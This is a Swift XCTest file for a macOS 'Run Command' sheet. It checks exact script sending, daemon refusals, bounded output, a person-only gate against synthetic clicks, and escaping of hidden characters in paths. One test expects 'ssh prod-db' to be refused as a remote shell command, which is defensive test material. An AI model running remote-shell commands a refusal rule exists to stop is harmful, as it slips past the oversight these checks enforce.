import XCTest
import AppKit

// Terminal > Run Command... (the sheet): one short, possibly multi-line command, run in a focus's directory
// without a terminal.
//
// Contract in brief:
//   * The sheet names the focus and the directory (`~` when the focus has none), says in one fixed line that
//     the command runs without a terminal, and gives the editor the keyboard.
//   * Run sends exactly one `run_command_start` whose script is the editor's text byte for byte (lines, tabs,
//     quotes, a trailing newline), as a modal gesture, and nothing else. An empty editor sends nothing.
//   * The daemon is the authority on refusals: the sheet shows a sentence for the code (the daemon's own
//     wording for a remote shell and for the limit), goes back to editing and leaves no card behind.
//   * Once the daemon starts the run the sheet shows its output as it arrives and a Stop; closing the sheet
//     never stops the run; a flood of output cannot build an unbounded view.
//   * Run and Stop act only for a person: a synthetic click or key (app-control), a stale event and an
//     Accessibility press with VoiceOver off send nothing and are reported to the daemon, once. The QA
//     instance is let through.
//
// Driven for real: a real sheet on a real (offscreen) window, a store whose daemon is a list of captured frames.

final class RunCommandSheetTests: RunCommandTestCase {

    private let fixedLine = "Runs without a terminal: no input, no prompts. Stops after 30 minutes."

    /// Types `text` and presses Run as a person.
    private func run(_ text: String, in r: SheetRig) {
        r.sheet.editor.typeAsPerson(text)
        r.sheet.performRun(event: RunEvents.human(in: r.window))
    }

    /// A sheet whose run the daemon has started: returns the run's id.
    @discardableResult
    private func runningSheet(_ rig: RunStoreRig, script: String = "make test", runId: String = "run-1",
                              gate: RunCommandGate? = nil) -> SheetRig {
        let r = makeSheet(rig, gate: gate)
        run(script, in: r)
        rig.daemonStartsLastRequest(runId: runId)
        return r
    }

    // MARK: What the sheet shows

    func testTheSheetNamesTheFocusAndTheDirectoryItRunsIn() {
        let r = makeSheet(RunStoreRig(), focusName: "Billing", cwd: "/Users/dev/billing")
        let texts = RunViews.visibleTexts(in: r.window.contentView!)

        XCTAssertTrue(texts.contains { $0.contains("Billing") }, "the focus name is shown: \(texts)")
        XCTAssertTrue(texts.contains { $0.contains("/Users/dev/billing") }, "the directory is shown: \(texts)")
    }

    func testAFocusWithNoDirectoryShowsTheHomeDirectoryAsATilde() {
        let r = makeSheet(RunStoreRig(), focusName: "Scratch", cwd: nil)
        let texts = RunViews.visibleTexts(in: r.window.contentView!)

        XCTAssertTrue(texts.contains { $0.contains("~") }, "the home directory shows as ~: \(texts)")
        XCTAssertFalse(texts.contains { $0.contains("/") }, "no path is invented for a focus with none: \(texts)")
    }

    func testTheSheetSaysItRunsWithoutATerminalInOneFixedLine() {
        let r = makeSheet(RunStoreRig())
        XCTAssertTrue(RunViews.visibleTexts(in: r.window.contentView!).contains(fixedLine))
    }

    func testTheEditorStartsEmptyAndHasTheKeyboard() {
        let r = makeSheet(RunStoreRig())
        XCTAssertEqual(r.sheet.editor.string, "")
        XCTAssertTrue(r.window.firstResponder === r.sheet.editor, "the editor has the keyboard")
        XCTAssertTrue(r.sheet.editor.isEditable)
    }

    func testRunIsCommandReturnAndCancelIsEscape() {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        XCTAssertEqual(r.sheet.runButton.title, "Run")
        XCTAssertEqual(r.sheet.cancelButton.keyEquivalent, "\u{1b}")
        // ⌘Return is the window's key equivalent: the key event itself goes through the person-only gate.
        r.sheet.editor.typeAsPerson("echo one")
        let event = NSEvent.keyEvent(with: .keyDown, location: .zero, modifierFlags: [.command],
                                     timestamp: ProcessInfo.processInfo.systemUptime,
                                     windowNumber: r.window.windowNumber, context: nil,
                                     characters: "\r", charactersIgnoringModifiers: "\r",
                                     isARepeat: false, keyCode: 36)!
        XCTAssertTrue(r.window.performKeyEquivalent(with: event))
        XCTAssertEqual(rig.sent.starts.count, 1, "⌘Return runs the command")
        XCTAssertEqual(rig.sent.starts.first?.script, "echo one")
    }

    func testAnOfferedCommandOpensPrefilledAndNamesWhoOfferedIt() {
        let r = makeSheet(RunStoreRig(), initialText: "git status --short",
                          source: .offered(agent: "Archie", focus: "Billing"))
        let texts = RunViews.visibleTexts(in: r.window.contentView!)

        XCTAssertEqual(r.sheet.editor.string, "git status --short")
        XCTAssertTrue(texts.contains { $0.contains("Archie") && $0.contains("Billing") && $0.contains("Offered") },
                      "the source is named: \(texts)")
    }

    func testACommandYouTypeNamesNoSource() {
        let r = makeSheet(RunStoreRig(), initialText: "ls")
        let texts = RunViews.visibleTexts(in: r.window.contentView!)
        XCTAssertFalse(texts.contains { $0.contains("Offered") || $0.contains("Source") }, "\(texts)")
    }

    // MARK: Run

    func testRunSendsExactlyOneStartWithTheEditorTextByteForByte() {
        let rig = RunStoreRig()
        let r = makeSheet(rig, cwd: "/Users/dev/billing", tag: "focus-9")
        let script = "set -e\n\tif [ \"$X\" = 'y' ]; then\n  echo \"it's \\\"done\\\"\" `date`\nfi\ncafé 😀 \u{0301}\n\n"

        run(script, in: r)

        XCTAssertEqual(rig.sent.frames.count, 1, "Run sends one frame and nothing else: \(rig.sent.frames)")
        let start = rig.sent.starts.first
        XCTAssertNotNil(start)
        XCTAssertTrue(RunViews.sameBytes(start?.script ?? "", script), "the script is not the editor's text byte for byte")
        XCTAssertEqual(start?.tag, "focus-9")
        XCTAssertEqual(start?.cwd, "/Users/dev/billing")
        XCTAssertEqual(start?.gesture, .modal)
        XCTAssertTrue(rig.sent.refusalReports.isEmpty, "a person's press is not reported")
    }

    func testTheStartFrameCarriesTheScriptByteForByteInItsJSON() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig, cwd: "/Users/dev/billing")
        let script = "echo 'a\tb' \"c\"\n\ttrailing newline follows\n"

        run(script, in: r)

        let frame = try XCTUnwrap(rig.sent.frames.first)
        let object = try XCTUnwrap(try JSONSerialization.jsonObject(with: try XCTUnwrap(frame.encoded())) as? [String: Any])
        XCTAssertEqual(object["type"] as? String, "run_command_start")
        XCTAssertEqual(object["gesture"] as? String, "modal")
        XCTAssertTrue(RunViews.sameBytes(try XCTUnwrap(object["script"] as? String), script))
        XCTAssertNotNil(object["client_request_id"] as? String)
    }

    func testAFocusWithNoDirectoryStartsTheCommandWithNoDirectory() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig, cwd: nil)
        run("pwd", in: r)

        let start = try XCTUnwrap(rig.sent.starts.first)
        XCTAssertNil(start.cwd, "the daemon picks its home directory")
        let object = try XCTUnwrap(try JSONSerialization.jsonObject(with: try XCTUnwrap(rig.sent.frames[0].encoded())) as? [String: Any])
        XCTAssertNil(object["cwd"])
    }

    func testAPrefilledCommandRunsExactlyAsOffered() {
        let rig = RunStoreRig()
        let offered = "npm test -- --watch=false\n"
        let r = makeSheet(rig, initialText: offered, source: .offered(agent: "Archie", focus: "Billing"))

        r.sheet.performRun(event: RunEvents.human(in: r.window))

        XCTAssertEqual(rig.sent.starts.count, 1)
        XCTAssertTrue(RunViews.sameBytes(rig.sent.starts.first?.script ?? "", offered))
        XCTAssertEqual(rig.sent.starts.first?.gesture, .modal)
    }

    func testPressingRunTwiceStartsTheCommandOnce() {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        run("sleep 5", in: r)
        r.sheet.performRun(event: RunEvents.human(in: r.window))
        r.sheet.performRun(event: RunEvents.human(in: r.window))

        XCTAssertEqual(rig.sent.starts.count, 1)
    }

    func testAnEmptyOrWhitespaceOnlyEditorSendsNothingAndSaysSo() {
        for text in ["", "   ", "\n\n", " \t \n "] {
            let rig = RunStoreRig()
            let r = makeSheet(rig)

            run(text, in: r)

            XCTAssertTrue(rig.sent.frames.isEmpty, "\(text.debugDescription) sent \(rig.sent.frames)")
            XCTAssertFalse(r.sheet.errorText.isEmpty, "the person is told there is nothing to run")
            XCTAssertTrue(RunViews.visibleTexts(in: r.window.contentView!).contains(r.sheet.errorText))
            XCTAssertTrue(r.sheet.runButton.isEnabled, "the sheet is still waiting for a command")
        }
    }

    func testCancelClosesTheSheetAndSendsNothing() {
        let rig = RunStoreRig()
        var closed = 0
        let r = makeSheet(rig, onClose: { closed += 1 })
        r.sheet.editor.typeAsPerson("echo hi")

        r.sheet.cancelButton.performClick(nil)

        XCTAssertEqual(closed, 1)
        XCTAssertTrue(rig.sent.frames.isEmpty)
    }

    // MARK: The daemon refuses

    func testARemoteShellCommandShowsTheDaemonsOwnWording() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        run("ssh prod-db", in: r)
        let start = try XCTUnwrap(rig.sent.starts.first)

        rig.daemonRefuses(requestId: start.clientRequestId, code: "remote_shell_command",
                          detail: "ssh opens a remote shell: use Terminal > New Remote Shell.")

        XCTAssertTrue(RunViews.visibleTexts(in: r.window.contentView!)
            .contains { $0.contains("ssh opens a remote shell: use Terminal > New Remote Shell.") })
    }

    func testARemoteShellRefusalWithNoDetailSaysToUseNewRemoteShell() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        run("ssh prod-db", in: r)
        let start = try XCTUnwrap(rig.sent.starts.first)

        rig.daemonRefuses(requestId: start.clientRequestId, code: "remote_shell_command", detail: "")

        let texts = RunViews.visibleTexts(in: r.window.contentView!)
        XCTAssertTrue(texts.contains { $0.contains("Remote and production shells open only from Terminal > New Remote Shell") },
                      "\(texts)")
    }

    func testTheRunLimitSaysThreeCommandsAreAlreadyRunningInThisFocus() throws {
        for detail in ["", "3 commands are already running in this focus"] {
            let rig = RunStoreRig()
            let r = makeSheet(rig)
            run("sleep 60", in: r)
            let start = try XCTUnwrap(rig.sent.starts.first)

            rig.daemonRefuses(requestId: start.clientRequestId, code: "run_limit_reached", detail: detail)

            XCTAssertTrue(RunViews.visibleTexts(in: r.window.contentView!)
                .contains { $0.contains("3 commands are already running in this focus") },
                          "detail \(detail.debugDescription)")
        }
    }

    func testARefusalPutsTheSheetBackToEditingAndLeavesNoCardOrRecord() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig, tag: "focus-1")
        run("sleep 60", in: r)
        let start = try XCTUnwrap(rig.sent.starts.first)

        rig.daemonRefuses(requestId: start.clientRequestId, code: "run_limit_reached")

        XCTAssertTrue(RunViews.isVisible(r.sheet.runButton), "Run is back")
        XCTAssertTrue(r.sheet.runButton.isEnabled)
        XCTAssertTrue(r.sheet.editor.isEditable, "the person can fix the command")
        XCTAssertFalse(RunViews.isVisible(r.sheet.stopButton))
        XCTAssertFalse(RunViews.isVisible(r.sheet.output))
        XCTAssertTrue(rig.store.entries(forTag: "focus-1").isEmpty, "a refused start leaves no card")
        XCTAssertFalse(rig.store.hasRuns)
        XCTAssertEqual(r.sheet.editor.string, "sleep 60", "what they typed is kept")

        // And they can try again.
        r.sheet.performRun(event: RunEvents.human(in: r.window))
        XCTAssertEqual(rig.sent.starts.count, 2)
        XCTAssertNotEqual(rig.sent.starts[0].clientRequestId, rig.sent.starts[1].clientRequestId)
    }

    func testEveryOtherRefusalCodeShowsAFixedSentenceNeverTheDaemonsFreeText() throws {
        let codes = ["run_command_forbidden", "unknown_focus", "invalid_working_directory", "empty_command",
                     "command_too_long", "run_audit_unavailable", "shutting_down", "a_code_this_app_has_never_seen"]
        for code in codes {
            let rig = RunStoreRig()
            let r = makeSheet(rig)
            run("echo hi", in: r)
            let start = try XCTUnwrap(rig.sent.starts.first)

            rig.daemonRefuses(requestId: start.clientRequestId, code: code, detail: "INJECTED-FREE-TEXT-9d1c")

            XCTAssertFalse(r.sheet.errorText.isEmpty, "\(code): the person is told it did not run")
            XCTAssertFalse(r.sheet.errorText.contains("INJECTED-FREE-TEXT-9d1c"), "\(code): \(r.sheet.errorText)")
            XCTAssertTrue(RunViews.visibleTexts(in: r.window.contentView!).contains(r.sheet.errorText), code)
            XCTAssertTrue(r.sheet.runButton.isEnabled, "\(code): back to editing")
        }
    }

    func testARefusalForAnotherRequestDoesNotTouchThisSheet() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        run("echo hi", in: r)

        rig.daemonRefuses(requestId: "someone-elses-request", code: "run_limit_reached")

        XCTAssertTrue(r.sheet.errorText.isEmpty)
        XCTAssertFalse(r.sheet.runButton.isEnabled || RunViews.isVisible(r.sheet.runButton),
                       "the sheet is still waiting for its own answer")
    }

    // MARK: Running and finishing

    func testOnceTheDaemonStartsTheRunTheSheetShowsRunningAndStop() {
        let rig = RunStoreRig()
        let r = runningSheet(rig)

        XCTAssertTrue(RunViews.isVisible(r.sheet.stopButton), "Stop is offered while it runs")
        XCTAssertFalse(RunViews.isVisible(r.sheet.runButton))
        XCTAssertTrue(RunViews.isVisible(r.sheet.output), "the output area is shown")
        XCTAssertTrue(r.sheet.statusText.hasPrefix("Running"), r.sheet.statusText)
        XCTAssertFalse(r.sheet.editor.isEditable, "the command that is running cannot be edited")
    }

    func testOutputFramesAppendToTheOutputAsTheyArrive() {
        let rig = RunStoreRig()
        let r = runningSheet(rig)

        rig.daemonPrints("run-1", "compiling\n")
        XCTAssertEqual(r.sheet.output.text, "compiling\n")
        rig.daemonPrints("run-1", "linking\n")
        XCTAssertEqual(r.sheet.output.text, "compiling\nlinking\n")
    }

    func testOutputOfAnotherRunIsNotShown() {
        let rig = RunStoreRig()
        let r = runningSheet(rig, runId: "run-1")
        rig.store.ingest(.started(rig.runWire("run-2", script: "other")))

        rig.daemonPrints("run-2", "not mine\n")

        XCTAssertEqual(r.sheet.output.text, "")
    }

    func testClosingTheSheetDoesNotStopTheRun() {
        let rig = RunStoreRig()
        var closed = 0
        let r = makeSheet(rig, onClose: { closed += 1 })
        run("make test", in: r)
        rig.daemonStartsLastRequest(runId: "run-1")

        r.sheet.dismiss()

        XCTAssertEqual(closed, 1)
        XCTAssertTrue(rig.sent.stops.isEmpty, "closing never sends a stop")
        XCTAssertEqual(rig.store.record("run-1")?.isRunning, true, "its card keeps showing it running")
        // Output that arrives later has nowhere to go and does no harm.
        rig.daemonPrints("run-1", "still going\n")
        rig.daemonFinishes("run-1")
        XCTAssertTrue(rig.sent.stops.isEmpty)
    }

    func testFinishingShowsHowTheRunEndedAndWithdrawsStop() {
        let cases: [(RunOutcome, String)] = [(.exit(code: 0), "exit 0"), (.exit(code: 2), "exit 2"), (.stopped, "stopped"),
                                             (.timedOut, "timed out"), (.couldNotStart, "could not start")]
        for (outcome, text) in cases {
            let rig = RunStoreRig()
            let r = runningSheet(rig)
            rig.daemonPrints("run-1", "partial\n")

            rig.daemonFinishes("run-1", outcome, durationMs: 1500,
                               output: RunOutput(head: "final output\n", tail: "", omittedLines: 0))

            XCTAssertTrue(r.sheet.statusText.contains(text), "\(text): \(r.sheet.statusText)")
            XCTAssertTrue(RunViews.visibleTexts(in: r.window.contentView!).contains { $0.contains(text) }, text)
            XCTAssertFalse(RunViews.isVisible(r.sheet.stopButton), "\(text): nothing left to stop")
            XCTAssertEqual(r.sheet.output.text, "final output\n", "\(text): the daemon's kept output replaces the live tail")
        }
    }

    func testFinishingShowsHowLongItTook() {
        let rig = RunStoreRig()
        let r = runningSheet(rig)
        rig.daemonFinishes("run-1", .exit(code: 0), durationMs: 1500)
        XCTAssertTrue(r.sheet.statusText.contains("1.5 s"), r.sheet.statusText)
    }

    func testALostConnectionDoesNotLeaveTheSheetSayingRunningForever() {
        let rig = RunStoreRig()
        let r = runningSheet(rig)

        rig.store.connectionChanged(false)

        XCTAssertFalse(r.sheet.statusText.hasPrefix("Running"), r.sheet.statusText)
        XCTAssertFalse(RunViews.isVisible(r.sheet.stopButton))
    }

    // MARK: A flood of output

    func testAFloodOfOutputKeepsTheViewBoundedAndTheSheetFast() {
        let rig = RunStoreRig()
        let r = runningSheet(rig, script: "yes", runId: "flood")
        let started = Date()
        var peak = 0

        for i in 0..<100_000 {
            r.sheet.handle(.output(runId: "flood", text: "line \(i)\n"))
            if i % 1_000 == 0 { peak = max(peak, r.sheet.output.textLength) }
        }
        let elapsed = Date().timeIntervalSince(started)

        XCTAssertLessThanOrEqual(peak, RunOutputView.characterCeiling, "the view never held more than the ceiling")
        XCTAssertLessThanOrEqual(r.sheet.output.textLength, RunOutputView.characterCeiling)
        XCTAssertGreaterThan(r.sheet.output.textLength, 0)
        XCTAssertTrue(r.sheet.output.text.hasSuffix("line 99999\n"), "the newest output is what stays")
        XCTAssertFalse(r.sheet.output.text.hasPrefix("line 0\n"), "the oldest lines were dropped")
        XCTAssertLessThan(elapsed, 10, "100,000 output frames took \(elapsed) s")
    }

    func testOneHugeOutputFrameIsCutToTheCeilingAtOnceWithItsNewestTextKept() {
        for chunk in [String(repeating: "0123456789abcdef\n", count: 120_000),
                      String(repeating: "x", count: 2_000_000) + "THE-END"] {
            let rig = RunStoreRig()
            let r = runningSheet(rig, script: "yes", runId: "big")

            r.sheet.handle(.output(runId: "big", text: chunk))

            XCTAssertLessThanOrEqual(r.sheet.output.textLength, RunOutputView.characterCeiling)
            XCTAssertTrue(r.sheet.output.text.hasSuffix(chunk.suffix(8)), "the newest text stays")
        }
    }

    // MARK: Run and Stop answer only a person

    // The tests in this section hand the sheet's `perform*` methods an event (or none, for an Accessibility
    // press) directly: they pin the gate's verdict for each kind of input. That an Accessibility press on the
    // real buttons arrives with no event at all, whatever `NSApp.currentEvent` holds, is pinned in "The real
    // buttons" at the end of this file.

    func testRunDoesNothingForAnEventAppControlStampedAndReportsItOnce() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        r.sheet.editor.typeAsPerson("echo hi")

        r.sheet.performRun(event: try RunEvents.appControl(in: r.window))

        XCTAssertTrue(rig.sent.starts.isEmpty, "a synthetic Run must not run anything")
        XCTAssertEqual(rig.sent.refusalReports, [.run])
        XCTAssertEqual(rig.sent.frames.count, 1)
        XCTAssertTrue(r.sheet.runButton.isEnabled, "the sheet is untouched")
    }

    func testRunDoesNothingWhileAnAppControlRequestIsRunningEvenForAnEventThatLooksHuman() {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        r.sheet.editor.typeAsPerson("echo hi")
        SyntheticInputGate.begin()
        addTeardownBlock { SyntheticInputGate.end() }

        r.sheet.performRun(event: RunEvents.human(in: r.window))

        XCTAssertTrue(rig.sent.starts.isEmpty)
        XCTAssertEqual(rig.sent.refusalReports, [.run])
    }

    func testRunDoesNothingForAStaleEventAndReportsItOnce() {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        r.sheet.editor.typeAsPerson("echo hi")

        r.sheet.performRun(event: RunEvents.stale(in: r.window))

        XCTAssertTrue(rig.sent.starts.isEmpty)
        XCTAssertEqual(rig.sent.refusalReports, [.run])
    }

    func testRunDoesNothingForAnAccessibilityPressWithVoiceOverOffAndReportsItOnce() {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        r.sheet.editor.typeAsPerson("echo hi")

        r.sheet.performRun(event: nil)

        XCTAssertTrue(rig.sent.starts.isEmpty)
        XCTAssertEqual(rig.sent.refusalReports, [.run])
    }

    func testRunWorksForAnAccessibilityPressWhenVoiceOverIsOn() {
        let rig = RunStoreRig()
        let r = makeSheet(rig, gate: rig.gate(voiceOver: true))
        r.sheet.editor.typeAsPerson("echo hi")

        r.sheet.performRun(event: nil)

        XCTAssertEqual(rig.sent.starts.count, 1)
        XCTAssertTrue(rig.sent.refusalReports.isEmpty)
    }

    func testRunRefusedOnceStillWorksForAPersonsNextPress() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        r.sheet.editor.typeAsPerson("echo hi")
        r.sheet.performRun(event: try RunEvents.appControl(in: r.window))

        r.sheet.performRun(event: RunEvents.human(in: r.window))

        XCTAssertEqual(rig.sent.starts.count, 1)
    }

    func testTheQAInstanceLetsASyntheticRunThrough() throws {
        let rig = RunStoreRig()
        let r = makeSheet(rig, gate: rig.gate(allowsSynthetic: true))
        r.sheet.editor.typeAsPerson("echo hi")

        r.sheet.performRun(event: try RunEvents.appControl(in: r.window))

        XCTAssertEqual(rig.sent.starts.count, 1)
        XCTAssertTrue(rig.sent.refusalReports.isEmpty)
    }

    func testStopDoesNothingForAnEventAppControlStampedAndReportsItOnce() throws {
        let rig = RunStoreRig()
        let r = runningSheet(rig)

        r.sheet.performStop(event: try RunEvents.appControl(in: r.window))

        XCTAssertTrue(rig.sent.stops.isEmpty, "a synthetic Stop must not stop anything")
        XCTAssertEqual(rig.sent.refusalReports, [.stop])
    }

    func testStopDoesNothingForAStaleEventAndReportsItOnce() {
        let rig = RunStoreRig()
        let r = runningSheet(rig)

        r.sheet.performStop(event: RunEvents.stale(in: r.window))

        XCTAssertTrue(rig.sent.stops.isEmpty)
        XCTAssertEqual(rig.sent.refusalReports, [.stop])
    }

    func testStopDoesNothingForAnAccessibilityPressWithVoiceOverOffAndReportsItOnce() {
        let rig = RunStoreRig()
        let r = runningSheet(rig)

        r.sheet.performStop(event: nil)

        XCTAssertTrue(rig.sent.stops.isEmpty)
        XCTAssertEqual(rig.sent.refusalReports, [.stop])
    }

    func testAPersonsStopSendsExactlyOneStopForTheRun() {
        let rig = RunStoreRig()
        let r = runningSheet(rig, runId: "run-7")

        r.sheet.performStop(event: RunEvents.human(in: r.window))

        XCTAssertEqual(rig.sent.stops, ["run-7"])
        XCTAssertTrue(rig.sent.refusalReports.isEmpty)
    }

    func testTheQAInstanceLetsASyntheticStopThrough() throws {
        let rig = RunStoreRig()
        let r = runningSheet(rig, runId: "run-7", gate: rig.gate(allowsSynthetic: true))

        r.sheet.performStop(event: try RunEvents.appControl(in: r.window))

        XCTAssertEqual(rig.sent.stops, ["run-7"])
        XCTAssertTrue(rig.sent.refusalReports.isEmpty)
    }

    func testStopBeforeTheRunHasStartedSendsNothing() {
        let rig = RunStoreRig()
        let r = makeSheet(rig)
        run("sleep 60", in: r)   // sent; the daemon has not answered

        r.sheet.performStop(event: RunEvents.human(in: r.window))

        XCTAssertTrue(rig.sent.stops.isEmpty)
    }

    // MARK: The focus is marked while the sheet is open

    func testTheStoreKnowsWhichFocusHasTheSheetOpenUntilItCloses() {
        let rig = RunStoreRig()
        XCTAssertNil(rig.store.presentingTag)

        let r = makeSheet(rig, tag: "focus-7")
        XCTAssertEqual(rig.store.presentingTag, "focus-7")

        r.sheet.dismiss()
        XCTAssertNil(rig.store.presentingTag, "closing the sheet clears it")
    }

    // MARK: The directory is shown whole

    private func directoryLabel(_ r: SheetRig) -> NSTextField? {
        RunViews.label("run-directory", in: r.window.contentView!)
    }

    func testALongDirectoryIsShownInFullAndNeverTruncated() throws {
        let path = "/" + String(repeating: "d", count: 199)
        let r = makeSheet(RunStoreRig(), cwd: path)
        r.window.contentView?.layoutSubtreeIfNeeded()
        let label = try XCTUnwrap(directoryLabel(r), "the sheet has a directory label")

        XCTAssertEqual(path.count, 200, "harness")
        XCTAssertEqual(r.sheet.directoryLineText, "Directory: " + path)
        XCTAssertEqual(label.stringValue, "Directory: " + path, "the whole path is in the label")
        XCTAssertEqual(label.maximumNumberOfLines, 0, "as many lines as it needs")
        switch label.lineBreakMode {
        case .byTruncatingHead, .byTruncatingMiddle, .byTruncatingTail:
            XCTFail("the directory label truncates (\(label.lineBreakMode)): a cut path hides where the command runs")
        default:
            break
        }
    }

    func testALongDirectoryWrapsOverSeveralLines() throws {
        let path = "/" + String(repeating: "d", count: 199)
        let r = makeSheet(RunStoreRig(), cwd: path)
        r.window.contentView?.layoutSubtreeIfNeeded()
        let label = try XCTUnwrap(directoryLabel(r))
        let oneLine = NSLayoutManager().defaultLineHeight(for: try XCTUnwrap(label.font))

        XCTAssertGreaterThan(label.frame.height, oneLine * 1.9,
                             "a 200-character path is taller than one line (\(label.frame.height) vs \(oneLine))")
    }

    func testAHiddenCharacterInTheDirectoryIsShownAsAMarkerLikeOnTheCards() throws {
        let cwd = "/tmp/a\u{202E}b"
        let r = makeSheet(RunStoreRig(), cwd: cwd)
        let label = try XCTUnwrap(directoryLabel(r))
        let expected = "Directory: /tmp/a\u{2039}U+202E\u{203A}b"

        XCTAssertEqual(r.sheet.directoryLineText, expected)
        XCTAssertEqual(label.stringValue, expected)
        XCTAssertEqual(r.sheet.directoryLineText, "Directory: " + RunResultCardView.visible(cwd), "the cards' function")
    }

    // MARK: Plain Return is a new line; only Command-Return runs

    private func typedSheet(_ rig: RunStoreRig, _ text: String = "echo one") -> SheetRig {
        let r = makeSheet(rig)
        r.sheet.editor.typeAsPerson(text)
        return r
    }

    private let returnKeys: [(name: String, keyCode: UInt16, modifiers: NSEvent.ModifierFlags)] = [
        ("Return", 36, []),
        ("keypad Enter", 76, [.numericPad]),
        ("Shift-Return", 36, [.shift]),
        ("Option-Return", 36, [.option]),
        ("Control-Return", 36, [.control]),
    ]

    func testReturnWithoutCommandDoesNotRunAndIsNotReported() {
        for key in returnKeys {
            let rig = RunStoreRig()
            let r = typedSheet(rig)
            XCTAssertTrue(r.window.firstResponder === r.sheet.editor, "harness: the field has the keyboard")

            _ = r.window.performKeyEquivalent(with: RunEvents.key(in: r.window, keyCode: key.keyCode, modifiers: key.modifiers))

            XCTAssertTrue(rig.sent.starts.isEmpty, "\(key.name) ran the command")
            XCTAssertTrue(rig.sent.refusalReports.isEmpty, "\(key.name) was reported as a refusal")
            XCTAssertTrue(rig.sent.frames.isEmpty, "\(key.name) sent \(rig.sent.frames)")
            XCTAssertEqual(r.sheet.editor.string, "echo one", "\(key.name): the key equivalent itself changes nothing")
            XCTAssertEqual(r.sheet.phase, .editing, key.name)
        }
    }

    func testReturnInTheFieldInsertsANewLine() {
        // After `performKeyEquivalent` declines, AppKit delivers the key to the text view, which turns it into
        // `insertNewline:`. That command is called directly here: a new line, and nothing runs.
        let rig = RunStoreRig()
        let r = typedSheet(rig)

        r.sheet.editor.insertNewline(nil)

        XCTAssertEqual(r.sheet.editor.string, "echo one\n")
        XCTAssertEqual(r.sheet.lineCountText, "2 lines")
        XCTAssertTrue(rig.sent.frames.isEmpty)
    }

    func testReturnKeyDownReachesTheTextSystemAndNeverRuns() {
        for key in returnKeys {
            let rig = RunStoreRig()
            let r = typedSheet(rig)

            r.sheet.editor.keyDown(with: RunEvents.key(in: r.window, keyCode: key.keyCode, modifiers: key.modifiers))

            XCTAssertTrue(rig.sent.starts.isEmpty, "\(key.name) ran the command")
            XCTAssertTrue(rig.sent.refusalReports.isEmpty, "a person's \(key.name) is not a refusal")
            // What AppKit's input context makes of the key (a new line, or for Control-Return a break or space)
            // is its business; what must hold is that what was typed is still there and nothing ran.
            XCTAssertTrue(r.sheet.editor.string.hasPrefix("echo one"),
                          "\(key.name): \(r.sheet.editor.string.debugDescription)")
        }
    }

    func testCommandReturnRunsOnceForAPersonsEvent() {
        let keys: [(name: String, keyCode: UInt16, modifiers: NSEvent.ModifierFlags)] = [
            ("Command-Return", 36, [.command]),
            ("Command-keypad Enter", 76, [.command, .numericPad]),
        ]
        for key in keys {
            let rig = RunStoreRig()
            let r = typedSheet(rig)

            let handled = r.window.performKeyEquivalent(
                with: RunEvents.key(in: r.window, keyCode: key.keyCode, modifiers: key.modifiers))

            XCTAssertTrue(handled, key.name)
            XCTAssertEqual(rig.sent.starts.count, 1, "\(key.name) runs the command once")
            XCTAssertEqual(rig.sent.starts.first?.script, "echo one", key.name)
            XCTAssertTrue(rig.sent.refusalReports.isEmpty, key.name)
        }
    }

    func testAHeldCommandReturnDoesNotRunAndIsNotReported() {
        let rig = RunStoreRig()
        let r = typedSheet(rig)

        _ = r.window.performKeyEquivalent(with: RunEvents.key(in: r.window, keyCode: 36, modifiers: [.command], isARepeat: true))

        XCTAssertTrue(rig.sent.starts.isEmpty, "a key repeat is not a press")
        XCTAssertTrue(rig.sent.frames.isEmpty, "\(rig.sent.frames)")
    }

    func testARepeatAfterARefusedCommandReturnSendsAndReportsNothingMoreAndAFreshPressStillWorks() {
        let rig = RunStoreRig()
        let r = typedSheet(rig)
        let first = RunEvents.key(in: r.window, keyCode: 36, modifiers: [.command], appControl: true)
        XCTAssertTrue(SyntheticInputGate.isSynthetic(first), "harness: app-control stamped it")

        _ = r.window.performKeyEquivalent(with: first)
        XCTAssertTrue(rig.sent.starts.isEmpty, "a synthetic Command-Return runs nothing")
        XCTAssertEqual(rig.sent.refusalReports, [.run], "and is reported once")

        // The key is held: repeats follow, long enough after for a report to be allowed again.
        rig.clock.date.addTimeInterval(2)
        for stamped in [true, false] {
            let held = RunEvents.key(in: r.window, keyCode: 36, modifiers: [.command], isARepeat: true, appControl: stamped)
            XCTAssertTrue(held.isARepeat, "harness: a repeat (stamped: \(stamped))")
            _ = r.window.performKeyEquivalent(with: held)
        }
        XCTAssertTrue(rig.sent.starts.isEmpty, "a held key never starts anything")
        XCTAssertEqual(rig.sent.refusalReports, [.run], "and is not reported again")

        _ = r.window.performKeyEquivalent(with: RunEvents.key(in: r.window, keyCode: 36, modifiers: [.command]))
        XCTAssertEqual(rig.sent.starts.count, 1, "a person's next press runs it")
    }

    // MARK: A lost connection

    /// A sheet whose Run was sent and then the connection dropped: the command may or may not have started.
    private func lostSheet(_ rig: RunStoreRig, text: String = "make deploy",
                           gate: RunCommandGate? = nil) throws -> (r: SheetRig, start: RunSentFrames.Start) {
        let r = makeSheet(rig, tag: "focus-1", gate: gate)
        run(text, in: r)
        let start = try XCTUnwrap(rig.sent.starts.last, "harness: Run sent a start")
        rig.store.connectionChanged(false)
        return (r, start)
    }

    /// A run as the daemon's snapshot names it (no request id), started now unless told otherwise.
    private func wireRun(_ id: String, script: String, startedAt: Date = Date(), outcome: RunOutcome? = nil,
                         durationMs: Int? = nil) -> RunCommandRunWire {
        RunCommandRunWire(runId: id, clientRequestId: nil, tag: "focus-1", script: script, cwd: "/Users/dev/billing",
                          startedAt: startedAt, source: "typed", gesture: "modal", outcome: outcome,
                          durationMs: durationMs, output: .empty)
    }

    /// The daemon connection comes back and its snapshot arrives whole.
    private func reconnect(_ rig: RunStoreRig, runs: [RunCommandRunWire]) {
        rig.store.connectionChanged(true)
        rig.store.ingest(.snapshotBegin(runs: runs.count))
        for run in runs { rig.store.ingest(.snapshotRun(run)) }
        rig.store.ingest(.snapshotEnd(delivered: runs.count, failed: 0))
    }

